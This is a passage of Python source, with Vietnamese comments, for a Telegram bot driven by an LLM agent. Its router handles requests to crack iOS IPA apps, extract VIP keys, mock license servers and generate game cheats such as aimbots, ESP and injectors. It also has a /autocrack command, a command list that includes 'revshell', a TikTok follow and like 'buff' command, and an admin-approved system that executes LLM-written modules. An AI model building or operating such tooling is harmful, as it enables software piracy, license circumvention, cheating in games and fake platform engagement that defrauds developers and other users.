    """Chạy quyết định của router bằng đường có sẵn (task op / kind / handler)."""
    kind = dec.get("kind") or "legacy"
    intent = dec.get("intent") or ""
    payload = dict(dec.get("payload") or {})
    payload.pop("use_last_upload", None)
    if not payload.get("path"):
        cur = _current_file(message.from_user.id)
        if cur:
            payload["path"] = str(cur)
    payload["request"] = payload.get("request") or message.text
    payload["task"] = payload.get("task") or message.text

    # handler cũ dùng trực tiếp
    direct = SMART_DIRECT
    if intent in direct:
        fn, wants_args = direct[intent]
        if wants_args:
            return await fn(message, _cmdobj(intent, _smart_args(dec)))
        return await fn(message)

    if intent in ("secrets", "unpack"):
        return await launch(message.chat.id, message.from_user.id,
                            dec.get("title") or "V89", "analyze",
                            {"mode": intent, "path": payload.get("path", "")})
    if intent == "strings":
        return await launch(message.chat.id, message.from_user.id,
                            "🔤 Strings", "analyze",
                            {"mode": "strings", "path": payload.get("path", "")})

    if kind in ("menu", "code", "project", "doc"):
        return await launch(message.chat.id, message.from_user.id,
                            dec.get("title") or "V89", kind,
                            {"request": payload.get("request") or message.text})

    ops = SMART_OPS
    op = ops.get(intent)
    if op:
        payload.setdefault("mode", "auto")
        return await _launch_legacy(message, dec.get("title") or "V89", op=op, **payload)

    # lệnh đã có handler riêng (patch / asm / build / shell / download / git …)
    fn = _cmd_handlers().get(intent)
    if fn is not None:
        return await _call_cmd(fn, message, intent, _smart_args(dec))

    # không có đường riêng → agent tự chọn tool
    return await _launch_legacy(message, dec.get("title") or f"🤖 {message.text[:28]}",
                                op="agent", task=payload.get("task") or message.text)


async def smart_try(message: Message, text: str) -> bool:
    """Trả True nếu router đã xử lý (kể cả khi phải hỏi lại 1 câu)."""
    if _smart is None or not SMART_ROUTER_ON:
        return False
    uid = message.from_user.id
    cur = _current_file(uid)
    pend = SMART_PENDING.get(uid) or {}
    merged = f"{pend.get('text', '')} {text}".strip() if pend else text
    dec = _smart.route(merged, has_file=bool(cur), file_path=str(cur or ""))
    intent = dec.get("intent") or ""
    # câu phụ trả lời đúng câu hỏi trước đó → bổ sung tham số rồi chạy
    if pend:
        if intent == pend.get("intent") or dec.get("confidence", 0) < SMART_MIN_CONF:
            dec = _smart.route(merged, has_file=bool(cur), file_path=str(cur or ""))
            if dec.get("intent") != pend.get("intent"):
                dec["intent"] = pend["intent"]
                byid = getattr(_smart, "BY_ID", {}).get(pend["intent"])
                if byid is not None:
                    dec["op"], dec["kind"] = byid.op, byid.kind
                    dec["title"] = byid.title
                    dec["confidence"] = max(float(dec.get("confidence") or 0), 0.7)
    if dec.get("missing") and dec.get("question"):
        SMART_PENDING[uid] = {"text": merged, "intent": dec.get("intent")}
        await send_html(message.chat.id, html_escape(dec["question"]))
        return True
    if float(dec.get("confidence") or 0) < SMART_MIN_CONF:
        return False
    SMART_PENDING.pop(uid, None)
    await smart_dispatch(message, dec)
    return True


@dp.message(Command("smart"))
async def cmd_smart(message: Message, command: CommandObject) -> None:
    if _smart is None:
        return await send_html(message.chat.id, "❌ thiếu module smartrouter.py")
    q = (command.args or "").strip()
    if q:
        dec = _smart.route(q, has_file=bool(_current_file(message.from_user.id)),
                           file_path=str(_current_file(message.from_user.id) or ""))
        info = (f"<b>Ý hiểu:</b> {html_escape(dec.get('intent') or '?')} "
                f"({float(dec.get('confidence') or 0):.0%})\n"
                f"<b>Tham số:</b> <code>{html_escape(json.dumps(dec.get('params') or {}, ensure_ascii=False, default=str))}</code>")
        await send_html(message.chat.id, info)
        return await smart_dispatch(message, dec)
    await send_html(message.chat.id,
                    "<b>🧠 SMART ROUTER</b> — nhắn câu tự do là bot tự chọn việc.\n\n"
                    f"{_smart.catalog_md()}\n\n"
                    "<b>Ví dụ</b>\n"
                    "• <code>crack file ipa này đi</code>\n"
                    "• <code>phân tích sâu app này</code>\n"
                    "• <code>lấy key vip của ipa</code>\n"
                    "• <code>mock license server</code>\n"
                    "Không khớp lệnh nào → tự chuyển agent.")


@dp.message(Command("autocrack"))
async def cmd_auto(message: Message, command: CommandObject) -> None:
    path = await _need_file(message)
    if not path:
        return
    args = (command.args or "").split()
    udid = next((a for a in args if re.fullmatch(r"[0-9A-Fa-f-]{12,40}", a)), "")
    mode = "full" if any(a.lower() in ("full", "all", "het", "hết", "toanbo") for a in args) else "auto"
    await _launch_legacy(message, f"🧠 Auto crack {path.name}", op="autocrack",
                         path=str(path), udid=udid, mode=mode)


# [CRACK-REMOVED] @dp.message(Command("deep"))
async def cmd_deep(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    await _launch_legacy(message, f"🔬 Deep {path.name}", op="deepan", path=str(path))


# ═══════════════════════════════════════════════════════════════════════════════
# 27. INTENT ROUTER (1 handler text duy nhất — không trùng filter)
# ═══════════════════════════════════════════════════════════════════════════════
RE_MENU = re.compile(r"\b(tạo|tao|làm|lam|dựng|dung|build|create|make)\b.{0,24}\bmenu\b", re.I)
RE_PROJECT = re.compile(r"\b(dự án|du an|project|codex|fullstack|full-stack|toàn bộ (app|ứng dụng))\b", re.I)
RE_DOC = re.compile(r"\b(tài liệu|tai lieu|readme|hướng dẫn sử dụng|api ?doc|documentation)\b", re.I)
RE_CODE = re.compile(
    r"\b(viết|viet|code|làm|lam|tạo|tao|generate|build|sửa|fix)\b.{0,60}"
    r"\b(code|tool|app|script|dll|exe|so|cheat|hack|bot|plugin|module|"
    r"injector|esp|aimbot|trainer|menu|game|memory|hook|frida)\b",
    re.I,
)


async def route_text(message: Message, text: str) -> None:
    text = (text or "").strip()
    if not text:
        return
    uid = message.from_user.id
    chat_id = message.chat.id
    # ── [AGENT-MODE] UNIFIED: mọi text không phải lệnh → agent loop ─────────
    if vip_agent_loop is not None and vip_modules_ready():
        try:
            ws = Path(str(WORKSPACE_DIR)) / str(chat_id)
            ws.mkdir(parents=True, exist_ok=True)
            await vip_agent_loop.run_agent(message, bot, chat_id, text, ws)
            return
        except Exception:  # noqa: BLE001
            log.warning("agent loop lỗi → fallback", exc_info=True)
    history = load_history(uid, 12)
    save_history(uid, "user", text)

    # ── 2.5 · SMART ROUTER: nhắn gì cũng hiểu, khỏi gõ lệnh ──
    try:
        if await smart_try(message, text):
            return
    except Exception:  # noqa: BLE001
        log.debug("smart router lỗi", exc_info=True)

    if RE_MENU.search(text) and llm_available():
        return await build_menu_now(message, text)
    if RE_DOC.search(text) and llm_available():
        return await launch(chat_id, uid, "📄 Doc", "doc", {"request": text})
    if RE_PROJECT.search(text) and llm_available():
        return await launch(chat_id, uid, "📦 Project", "project", {"request": text})
    if RE_CODE.search(text) and llm_available():
        return await launch(chat_id, uid, f"💻 Code: {truncate(text, 40)}", "code",
                            {"request": text, "language": "auto",
                             "target": "auto", "build": True})

    # chat thường
    if not llm_available():
        return await send_html(chat_id, NO_LLM + "\n\nCác lệnh có sẵn: /code /project /doc /menu /tpl")
    # ── [VIP-INTEGRATION] pipeline mới: routing → memory → compact → agent tools
    #    → reasoning. Nếu không chạy được thì rơi xuống nhánh chat cũ bên dưới. ──
    if vip_modules_ready():
        try:
            if await vip_handle_chat(message, text, history):
                return
        except Exception:  # noqa: BLE001
            log.warning("vip pipeline lỗi → fallback chat cũ", exc_info=True)
    status = await bot.send_message(chat_id, "🤖 …")
    try:
        system = chat_system_prompt()
        msgs = [{"role": "system", "content": system}] + history
        answer = await llm_chat(msgs, max_tokens=2000)
        save_history(uid, "assistant", answer)
        with contextlib.suppress(Exception):
            await bot.delete_message(chat_id, status.message_id)
        await send_plain(chat_id, truncate(answer, 3800))
    except Exception as exc:  # noqa: BLE001
        with contextlib.suppress(Exception):
            await bot.edit_message_text(chat_id, status.message_id,
                                        f"❌ {truncate(str(exc), 500)}")


@dp.message(Command("clear"))
async def cmd_clear(message: Message, state: FSMContext) -> None:
    await state.clear()
    clear_history(message.from_user.id)
    # ── [VIP-INTEGRATION] xoá history của memory.py nhưng GIỮ facts ──────────
    if vip_memory is not None:
        with contextlib.suppress(Exception):
            await vip_memory.store().clear(str(message.chat.id))
    await send_html(message.chat.id, "🧹 Đã xoá hội thoại (facts vẫn giữ).")


@dp.message(Command("forget"))
async def cmd_forget(message: Message, command: CommandObject) -> None:
    key = ((getattr(command, "args", "") or "") if command is not None else "").strip()
    # ── [VIP-INTEGRATION] /forget <key> → quên đúng 1 fact ───────────────────
    if key and vip_memory is not None:
        ok = False
        with contextlib.suppress(Exception):
            ok = await vip_memory.store().forget_fact(str(message.chat.id), key)
        return await send_html(
            message.chat.id,
            f"🧠 Đã quên <code>{html_escape(key)}</code>" if ok
            else f"❌ Không có fact <code>{html_escape(key)}</code>")
    clear_history(message.from_user.id)
    UPLOADS.pop(message.from_user.id, None)
    if vip_memory is not None:
        with contextlib.suppress(Exception):
            await vip_memory.store().clear(str(message.chat.id))
    await send_html(message.chat.id, "🧹 Đã xoá ký ức + file đang giữ.")


@dp.message(Command("cancel"))
async def cmd_cancel(message: Message, state: FSMContext) -> None:
    await state.clear()
    cancelled = 0
    # [AGENT-MODE] dừng agent + clear pending
    if vip_task_registry is not None:
        with contextlib.suppress(Exception):
            if vip_task_registry.cancel(message.chat.id):
                cancelled += 1
    if vip_memory is not None:
        with contextlib.suppress(Exception):
            await vip_memory.clear_pending(message.chat.id)
    for task in TASKS.values():
        if task.user_id == message.from_user.id and task.status == "running":
            task.cancel.set()
            cancelled += 1
    await send_html(message.chat.id, f"🛑 Đã hủy {cancelled} task và reset trạng thái.")


# handler text CUỐI CÙNG — chỉ một cái duy nhất, không trùng filter
REMOVED_CRACK_CMDS = ('apk', 'auto', 'crack_sop', 'crack_static', 'deep', 'extract_api', 'firestore', 'frida', 'frida_full', 'frida_json', 'frida_rc', 'frida_time', 'fuzz', 'game', 'gate', 'gatecfg', 'hookvip', 'inject_frida', 'iparev', 'keyclass', 'keyvip', 'lccrack', 'make_mod', 'mockvip', 'patch_key', 'resignvip', 'secrets', 'serverkey', 'srcpatch', 'sym', 'tpl', 'vipauto')

@dp.message(Command(*REMOVED_CRACK_CMDS))
async def cmd_removed_crack(message: Message, command: CommandObject) -> None:
    """[AGENT-MODE] 32 lệnh crack cũ đã bỏ → hướng user nhắn tự nhiên."""
    name = (getattr(command, "command", "") or "").strip()
    await send_html(
        message.chat.id,
        f"Lệnh <code>/{html_escape(name)}</code> đã bỏ. Nhắn tự nhiên "
        "<code>dịch ngược &lt;file&gt;</code> hoặc gửi file IPA lên nhé.")


@dp.message(F.text, ~F.text.startswith("/"))
async def handle_text(message: Message) -> None:
    await route_text(message, message.text or "")


# ═══════════════════════════════════════════════════════════════════════════════
# 28. MIDDLEWARE
# ═══════════════════════════════════════════════════════════════════════════════
class WhitelistMiddleware(BaseMiddleware):
    async def __call__(self, handler: Any, event: Any, data: Dict[str, Any]) -> Any:
        # ── [VIP-INTEGRATION] ALLOWED_TELEGRAM_ID: chỉ đúng 1 user được dùng bot ──
        if ALLOWED_TELEGRAM_ID and ALLOWED_TELEGRAM_ID.lstrip("-").isdigit():
            _user = data.get("event_from_user")
            if _user and int(_user.id) != int(ALLOWED_TELEGRAM_ID):
                return None
        if ALLOWED_USERS:
            user = data.get("event_from_user")
            if user and user.id not in ALLOWED_USERS:
                with contextlib.suppress(Exception):
                    await bot.send_message(user.id, "⛔ Bot đang ở chế độ riêng tư.")
                return None
        return await handler(event, data)


dp.message.outer_middleware(WhitelistMiddleware())
dp.callback_query.outer_middleware(WhitelistMiddleware())


# ═══════════════════════════════════════════════════════════════════════════════
# 2.1 · MỤC 15 — SELF-MODIFYING BOT
#   Bot gặp lệnh Telegram chưa có handler → sinh module mới trong ./selfmod/,
#   xác nhận qua ADMIN_IDS rồi os.execv để nạp lại. Có boot-guard chống tự sát:
#   3 lần restart trong 90s thì module mới nhất bị disable tự động.
# ═══════════════════════════════════════════════════════════════════════════════
SELFMOD_DIR = BASE / "selfmod"
SELFMOD_STATE = SELFMOD_DIR / "_state.json"
SELFMOD_MAX_RESTARTS = env_int("SELFMOD_MAX_RESTARTS", 3)
SELFMOD_RESTART_WINDOW = env_int("SELFMOD_RESTART_WINDOW", 90)
SELFMOD_HANDLERS: Dict[str, List[str]] = {}   # command → tên module
PENDING_SELFMOD: Dict[int, Dict[str, str]] = {}


def is_admin(user_id: int) -> bool:
    return bool(ADMIN_IDS) and int(user_id) in ADMIN_IDS


def selfmod_ready() -> Tuple[bool, str]:
    if not SELFMOD_ENABLED:
        return False, "SELFMOD_ENABLED=0 trong .env → đã tắt self-modifying."
    if not ADMIN_IDS:
        return False, ("Chưa cấu hình <code>ADMIN_IDS</code> trong .env nên mình không dám bật "
                       "tự sửa code. Thêm <code>ADMIN_IDS=&lt;telegram_id của bạn&gt;</code> rồi khởi động lại.")
    return True, ""


def _selfmod_state() -> Dict[str, Any]:
    with contextlib.suppress(Exception):
        if SELFMOD_STATE.exists():
            data = json.loads(SELFMOD_STATE.read_text("utf-8"))
            if isinstance(data, dict):
                return data
    return {"restarts": [], "last_module": ""}


def _selfmod_save_state(data: Dict[str, Any]) -> None:
    SELFMOD_DIR.mkdir(parents=True, exist_ok=True)
    with contextlib.suppress(Exception):
        SELFMOD_STATE.write_text(json.dumps(data, ensure_ascii=False, indent=1), "utf-8")


def selfmod_modules() -> List[Path]:
    if not SELFMOD_DIR.exists():
        return []
    return sorted(p for p in SELFMOD_DIR.glob("*.py") if not p.name.startswith("_"))


def validate_selfmod_source(source: str) -> Tuple[bool, str]:
    """Kiểm tra module sinh ra: syntax, có COMMAND + async handle, không tự giết process."""
    try:
        tree = ast.parse(source)
    except SyntaxError as exc:
        return False, f"SyntaxError dòng {exc.lineno}: {exc.msg}"

    command = None
    has_handle = False
    for node in tree.body:
        if isinstance(node, ast.Assign) and len(node.targets) == 1:
            tgt = node.targets[0]
            if isinstance(tgt, ast.Name) and tgt.id == "COMMAND" and isinstance(node.value, ast.Constant):
                command = str(node.value.value).strip().lstrip("/")
        if isinstance(node, ast.AsyncFunctionDef) and node.name == "handle":
            has_handle = True
        # module-level vòng lặp vô hạn hoặc asyncio.run() sẽ treo bot lúc import
        if isinstance(node, ast.While):
            return False, "có vòng while ở cấp module (sẽ treo bot khi import)"
        if isinstance(node, ast.Expr) and isinstance(node.value, ast.Call):
            fn = node.value.func
            if isinstance(fn, ast.Attribute) and fn.attr in ("run",) and isinstance(fn.value, ast.Name) \
                    and fn.value.id == "asyncio":
                return False, "gọi asyncio.run() ở cấp module là không được"

    if not command:
        return False, 'thiếu biến COMMAND = "tên_lệnh" ở cấp module'
    if not re.fullmatch(r"[a-z0-9_]{1,32}", command):
        return False, f"COMMAND '{command}' chỉ được dùng a-z, 0-9, _ (≤32 ký tự)"
    if not has_handle:
        return False, "thiếu 'async def handle(message, command)'"

    banned = ("os.execv", "os.execve", "os._exit", "sys.exit", "os.kill(os.getpid")
    for token in banned:
        if token in source:
            return False, (f"module chứa {token} — bot tự quản việc restart, "
                           "handler không được tự giết process")
    return True, command


def selfmod_write(command: str, description: str, source: str) -> Path:
    ok, err = validate_selfmod_source(source)
    if not ok:
        raise V89Error(f"module không hợp lệ: {err}")
    SELFMOD_DIR.mkdir(parents=True, exist_ok=True)
    path = SELFMOD_DIR / f"cmd_{command}.py"
    header = (f'# auto-generated by /selfadd — {now_iso()}\n'
              f'# lệnh: /{command} — {description}\n')
    path.write_text(header + source.strip() + "\n", "utf-8")
    return path


SELFMOD_PROMPT = """Viết MỘT module Python cho bot aiogram 3 để xử lý lệnh Telegram /{command}.
Mô tả yêu cầu: {description}

Ràng buộc bắt buộc:
- Chỉ trả về code Python thuần, KHÔNG markdown, KHÔNG ``` .
- Bắt buộc có: COMMAND = "{command}"  và  async def handle(message, command):
- handler chỉ dùng thư viện đã import sẵn trong namespace: asyncio, json, re, os, Path, bot, dp,
  send_html(chat_id, text), send_plain, send_doc, code_block(text, limit), html_escape, truncate,
  human_bytes, user_dir(user_id), llm_text(prompt, system="", max_tokens=...), ToolBox41(user_id, chat_id),
  agent_dispatch(chat_id, user_id, task_text), ash(cmd, timeout), run_in_thread(fn, ...), log.
- Gửi trả lời cho người dùng bằng: await send_html(message.chat.id, "...")  (text HTML).
- Lấy tham số bằng: (command.args or "").strip()
- Nếu thiếu tham số thì hướng dẫn cách dùng, đừng crash.
- KHÔNG gọi os.execv / os._exit / sys.exit. KHÔNG có while True ở cấp module.
- Bắt exception khi gọi tool/network, trả lỗi gọn cho người dùng.
"""


async def selfmod_generate(command: str, description: str, card: Optional["Card"] = None) -> str:
    """Gọi LLM sinh module; validate; sai thì nhắc lại 1 lượt kèm lỗi cụ thể."""
    system = ("Bạn viết module Python cho bot aiogram 3. Chỉ xuất code, không giải thích, "
              "không markdown fence.")
    prompt = SELFMOD_PROMPT.format(command=command, description=description)
    raw = await llm_text(prompt, system=system, max_tokens=2200)
    code = _strip_code_fence(raw)
    ok, info = validate_selfmod_source(code)
    if ok:
        return code
    if card:
        await card.log(f"↩️ module sinh ra lỗi ({info}) → nhắc LLM sửa")
    fix_prompt = (
        f"{prompt}\n\nCODE BẠN VỪA VIẾT:\n{truncate(raw, 3000)}\n\n"
        f"LỖI KIỂM TRA: {info}\nSửa đúng lỗi trên, trả lại nguyên module hoàn chỉnh (chỉ code)."
    )
    raw2 = await llm_text(fix_prompt, system=system, max_tokens=2200)
    code2 = _strip_code_fence(raw2)
    ok2, info2 = validate_selfmod_source(code2)
    if not ok2:
        raise V89Error(f"LLM 2 lần vẫn trả module không hợp lệ: {info2}")
    return code2


def _strip_code_fence(text: str) -> str:
    body = (text or "").strip()
    body = re.sub(r"^```[a-zA-Z0-9_+-]*\s*", "", body)
    body = re.sub(r"\s*```$", "", body).strip()
    return body


def _selfmod_api() -> Dict[str, Any]:
    return {
        "bot": bot, "dp": dp, "BASE": BASE, "CFG": CFG, "log": log,
        "send_html": send_html, "send_plain": send_plain, "send_doc": send_doc,
        "send_text_as_file": send_text_as_file, "code_block": code_block,
        "html_escape": html_escape, "truncate": truncate, "human_bytes": human_bytes,
        "user_dir": user_dir, "llm_text": llm_text, "llm_json": llm_json,
        "agent_dispatch": agent_dispatch, "ToolBox41": ToolBox41,
        "run_in_thread": run_in_thread, "ash": ash, "asyncio": asyncio, "json": json,
        "re": re, "os": os, "Path": Path, "Command": Command,
        "CommandObject": CommandObject, "Message": Message, "F": F,
        "new_task": new_task, "Card": Card, "BASE_DIR": BASE,
    }


def _load_one_selfmod(dp_: Dispatcher, path: Path) -> Optional[str]:
    """Nạp 1 module; trả COMMAND nếu đăng ký được."""
    source = path.read_text("utf-8")
    ok, info = validate_selfmod_source(source)
    if not ok:
        log.warning("selfmod bỏ qua %s: %s", path.name, info)
        return None
    ns: Dict[str, Any] = {"__name__": f"selfmod_{path.stem}", "__file__": str(path)}
    ns.update(_selfmod_api())
    try:
        exec(compile(source, str(path), "exec"), ns)  # noqa: S102 — module do chính bot sinh, đã validate
    except Exception as exc:  # noqa: BLE001
        log.warning("selfmod exec lỗi %s: %s", path.name, exc)
        return None

    command = str(ns.get("COMMAND") or info).strip().lstrip("/")
    handle = ns.get("handle")

    async def _wrapper(message: Message, command_obj: CommandObject) -> None:
        try:
            result = handle(message, command_obj)
            if inspect.isawaitable(result):
                await result
        except Exception as exc:  # noqa: BLE001
            log.exception("selfmod handler /%s lỗi", command)
            await send_html(message.chat.id, f"❌ /{command} lỗi: {html_escape(type(exc).__name__)}")

    if callable(handle):
        dp_.message.register(_wrapper, Command(command))
        SELFMOD_HANDLERS.setdefault(command, []).append(path.name)
        KNOWN_COMMANDS.add(command)

    # module nâng cao có thể tự đăng ký callback/handler riêng
    register = ns.get("register")
    if callable(register):
        with contextlib.suppress(Exception):
            maybe = register(dp_, bot)
            if inspect.isawaitable(maybe):
                asyncio.create_task(maybe)

    log.info("selfmod nạp: /%s (%s)", command, path.name)
    return command


def load_selfmod(dp_: Dispatcher) -> List[str]:
    loaded: List[str] = []
    for path in selfmod_modules():
        with contextlib.suppress(Exception):
            cmd = _load_one_selfmod(dp_, path)
            if cmd:
                loaded.append(cmd)
    return loaded


def selfmod_boot_guard() -> None:
    """Chống tự sát: restart quá nhiều lần trong thời gian ngắn → disable module mới nhất."""
    state = _selfmod_state()
    now = time.time()
    stamps = [float(t) for t in state.get("restarts", []) if isinstance(t, (int, float))]
    stamps = [t for t in stamps if now - t <= SELFMOD_RESTART_WINDOW]
    if len(stamps) >= SELFMOD_MAX_RESTARTS:
        mods = selfmod_modules()
        last = state.get("last_module") or (mods[-1].name if mods else "")
        target = SELFMOD_DIR / last if last else None
        if target and target.exists():
            bad = target.with_suffix(".py.disabled")
            with contextlib.suppress(Exception):
                target.rename(bad)
                log.error("boot-guard: %s restart %d lần/%ds → đã disable %s",
                          "selfmod", len(stamps), SELFMOD_RESTART_WINDOW, bad.name)
        state["restarts"] = []
        state["last_module"] = ""
        state["boot_guard_tripped"] = target.name if target else ""
        _selfmod_save_state(state)
        return
    stamps.append(now)
    state["restarts"] = stamps[-10:]
    _selfmod_save_state(state)


async def selfmod_mark_boot_ok(delay: float = 25.0) -> None:
    """Sau khi poll ổn định thì coi như boot thành công → xoá bộ đếm restart."""
    await asyncio.sleep(delay)
    state = _selfmod_state()
    state["restarts"] = []
    state["last_module"] = ""
    _selfmod_save_state(state)
    log.info("selfmod: boot ổn định, đã reset bộ đếm restart")


async def restart_bot(reason: str = "selfmod") -> None:
    """Nạp lại tiến trình bot bằng os.execv (giữ nguyên argv/env)."""
    log.warning("restart bot: %s", reason)
    state = _selfmod_state()
    state.setdefault("restarts", []).append(time.time())
    _selfmod_save_state(state)
    await close_http()
    for handler in logging.getLogger().handlers:
        with contextlib.suppress(Exception):
            handler.flush()
    with contextlib.suppress(Exception):
        await bot.session.close()
    os.execv(sys.executable, [sys.executable] + sys.argv)


def selfmod_remove(command: str) -> bool:
    command = command.strip().lstrip("/")
    path = SELFMOD_DIR / f"cmd_{command}.py"
    if not path.exists():
        return False
    with contextlib.suppress(Exception):
        path.unlink()
    SELFMOD_HANDLERS.pop(command, None)
    KNOWN_COMMANDS.discard(command)
    return True


async def cmd_selfadd(message: Message, command: CommandObject) -> None:
    ready, why = selfmod_ready()
    if not ready:
        return await send_html(message.chat.id, f"⚠️ {why}")
    if not is_admin(message.from_user.id):
        return await send_html(message.chat.id, "⛔ chỉ admin (ADMIN_IDS) được thêm handler.")
    raw = (command.args or "").strip()
    if not raw:
        return await send_html(
            message.chat.id,
            "Dùng: <code>/selfadd &lt;lệnh&gt; &lt;mô tả handler cần làm&gt;</code>\n"
            "VD: <code>/selfadd ping Kiểm tra bot còn sống, trả về thời gian uptime</code>\n"
            "Bot sẽ sinh module, cho bạn xem code, rồi mới restart.")
    parts = raw.split(maxsplit=1)
    name = parts[0].strip().lstrip("/").lower()
    desc = parts[1].strip() if len(parts) > 1 else "xử lý lệnh " + name
    if not re.fullmatch(r"[a-z0-9_]{1,32}", name):
        return await send_html(message.chat.id, "❌ tên lệnh chỉ dùng a-z, 0-9, _ (≤32 ký tự).")
    if name in KNOWN_COMMANDS:
        return await send_html(message.chat.id, f"⚠️ lệnh <code>/{name}</code> đã tồn tại — chọn tên khác.")

    status = await bot.send_message(message.chat.id, f"🧬 đang sinh handler cho /{name}…")
    try:
        code = await selfmod_generate(name, desc)
    except Exception as exc:  # noqa: BLE001
        with contextlib.suppress(Exception):
            await bot.edit_message_text(message.chat.id, status.message_id,
                                        f"❌ {truncate(str(exc), 500)}")
        return
    PENDING_SELFMOD[message.from_user.id] = {"command": name, "desc": desc, "code": code}
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text="✅ Ghi file + restart", callback_data=f"selfmod:go:{name}"),
        InlineKeyboardButton(text="❌ Huỷ", callback_data="selfmod:no"),
    ]])
    with contextlib.suppress(Exception):
        await bot.delete_message(message.chat.id, status.message_id)
    await send_html(
        message.chat.id,
        f"🧬 Module cho <code>/{name}</code> đã sinh xong (đã qua validate):\n"
        f"{code_block(code, 2400)}\n\n"
        f"Bấm nút dưới để ghi vào <code>selfmod/cmd_{name}.py</code> và restart bot. "
        f"Nếu lỗi sau restart, boot-guard sẽ tự disable module này.",
        kb,
    )


async def cmd_selfmods(message: Message) -> None:
    mods = selfmod_modules()
    if not mods:
        return await send_html(message.chat.id,
                               "📭 chưa có module tự sinh nào. Dùng <code>/selfadd</code> để thêm.")
    lines = ["🧬 <b>Module tự sinh</b>"]
    for path in mods:
        lines.append(f"  · <code>{html_escape(path.name)}</code> "
                     f"({human_bytes(path.stat().st_size)}) — {now_iso()}")
    disabled = sorted(SELFMOD_DIR.glob("*.disabled")) if SELFMOD_DIR.exists() else []
    if disabled:
        lines.append("\n🚫 bị boot-guard disable: " + ", ".join(html_escape(p.name) for p in disabled[:10]))
    lines.append(f"\nĐang nạp: {', '.join(sorted(KNOWN_COMMANDS & set(SELFMOD_HANDLERS))) or '—'}")
    await send_html(message.chat.id, "\n".join(lines))


async def cmd_selfrm(message: Message, command: CommandObject) -> None:
    ready, why = selfmod_ready()
    if not ready:
        return await send_html(message.chat.id, f"⚠️ {why}")
    if not is_admin(message.from_user.id):
        return await send_html(message.chat.id, "⛔ chỉ admin được xoá module.")
    name = (command.args or "").strip().lstrip("/").lower()
    if not name:
        return await send_html(message.chat.id, "Dùng: <code>/selfrm &lt;lệnh&gt;</code>")
    if not selfmod_remove(name):
        return await send_html(message.chat.id, f"❌ không thấy <code>selfmod/cmd_{name}.py</code>")
    await send_html(message.chat.id,
                    f"🗑 đã xoá module /{name}. Restart để handler biến mất: /selfrestart")


async def cmd_selfrestart(message: Message) -> None:
    ready, why = selfmod_ready()
    if not ready:
        return await send_html(message.chat.id, f"⚠️ {why}")
    if not is_admin(message.from_user.id):
        return await send_html(message.chat.id, "⛔ chỉ admin được restart bot.")
    await send_html(message.chat.id, "♻️ đang restart để nạp lại module…")
    await asyncio.sleep(0.5)
    await restart_bot("admin /selfrestart")


async def cb_selfmod(callback: CallbackQuery) -> None:
    data = callback.data or ""
    uid = callback.from_user.id
    if not is_admin(uid):
        await callback.answer("⛔ chỉ admin", show_alert=True)
        return
    if data == "selfmod:no":
        PENDING_SELFMOD.pop(uid, None)
        await callback.message.edit_text("❌ đã huỷ, không ghi file nào.")
        await callback.answer()
        return
    if data.startswith("selfmod:go:"):
        name = data.split(":", 2)[2]
        pending = PENDING_SELFMOD.pop(uid, None)
        if not pending or pending.get("command") != name:
            await callback.answer("Không còn bản nháp — sinh lại bằng /selfadd", show_alert=True)
            return
        try:
            path = selfmod_write(name, pending.get("desc", ""), pending.get("code", ""))
        except Exception as exc:  # noqa: BLE001
            await callback.message.edit_text(f"❌ ghi module thất bại: {exc}")
            await callback.answer()
            return
        state = _selfmod_state()
        state["last_module"] = path.name
        _selfmod_save_state(state)
        await callback.message.edit_text(
            f"✅ đã ghi <code>{html_escape(path.name)}</code>.\n"
            f"Bot restart ngay bây giờ — sau ~5s gõ <code>/{name}</code> để thử."
        )
        await callback.answer("restart…")
        await asyncio.sleep(0.6)
        await restart_bot(f"selfadd /{name}")


KNOWN_COMMANDS: set[str] = {
    "agent", "apk", "asm", "build", "cancel", "clear", "code", "crack_sop",
    "crack_static", "deb", "disasm", "doc", "download", "extract_api", "firestore",
    "forget", "forget_repo", "frida", "frida_dump", "frida_full", "frida_gen",
    "frida_hook", "frida_jb", "frida_json", "frida_rc", "frida_ssl", "frida_time",
    "fuzz", "game", "get_strings", "imagine", "info", "inject_frida", "integrate",
    "learn_repo", "list_skills", "ls", "make_mod", "mem", "menu", "migrate", "mode",
    "models", "pack", "patch", "patch_key", "project", "rag", "revshell", "save",
    "scan", "script", "secrets", "selfadd", "selfmods", "selfrestart", "selfrm",
    "shell", "snippets", "start", "status", "strings", "sym", "test_api",
    "toolchains", "tpl", "unpack", "vipauto", "signipa",
    "owngate", "gate", "gatecfg",
}


class UnknownCommandMiddleware(BaseMiddleware):
    """Bắt lệnh chưa có handler → gợi ý /selfadd (chỉ với admin)."""

    async def __call__(self, handler: Callable, event: Any, data: Dict[str, Any]) -> Any:
        with contextlib.suppress(Exception):
            text = getattr(event, "text", None)
            from_user = getattr(event, "from_user", None)
            if isinstance(text, str) and text.startswith("/") and from_user is not None:
                name = text.split()[0][1:].split("@")[0].lower()
                if name and name not in KNOWN_COMMANDS and is_admin(from_user.id):
                    await send_html(
                        event.chat.id,
                        f"🤔 lệnh <code>/{html_escape(name)}</code> chưa có handler.\n"
                        f"Thêm tự động: <code>/selfadd {html_escape(name)} mô tả việc cần làm</code> "
                        f"(bot sinh code → bạn duyệt → restart).",
                    )
                    return None
        return await handler(event, data)


# ── đăng ký lệnh self-modifying (mục 15) ────────────────────────────────────
# ── /lccrack · LICENSE CRACK đa chiến lược (S1–S11, mọi runtime) ─────────────
# ─── /buff · TikTok buff follow/like (engine tik_boost) ───
@dp.message(Command("buff"))
async def cmd_buff(message: Message, command: CommandObject) -> None:
    """Buff follow/like TikTok: /buff <username|link> [follow|like] [số lượng]
    VD: /buff hotroke follow 100  ·  /buff https://vt.tiktok.com/xxxx like 50"""
    if not HAS_TIKBOOST:
        return await send_html(message.chat.id,
            "❌ thiếu <code>tik_boost.py</code> — upload engine lên server rồi restart bot.")
    args = (command.args or "").split()
    if not args:
        return await send_html(message.chat.id,
            "Dùng: <code>/buff &lt;username|link&gt; [follow|like] [số lượng]</code>\n"
            "VD: <code>/buff hotroke follow 100</code>")
    target = args[0]
    kind = args[1].lower() if len(args) > 1 else "follow"
    if kind not in ("follow", "like"):
        kind = "follow"
    amount = 50
    if len(args) > 2:
        with contextlib.suppress(ValueError):
            amount = int(args[2])
    await launch(message.chat.id, message.from_user.id,
                 f"🎵 TikTok buff {kind}", "legacy",
                 {"op": "tiktok_buff", "target": target, "kind": kind, "amount": amount})


# [CRACK-REMOVED] @dp.message(Command("lccrack"))
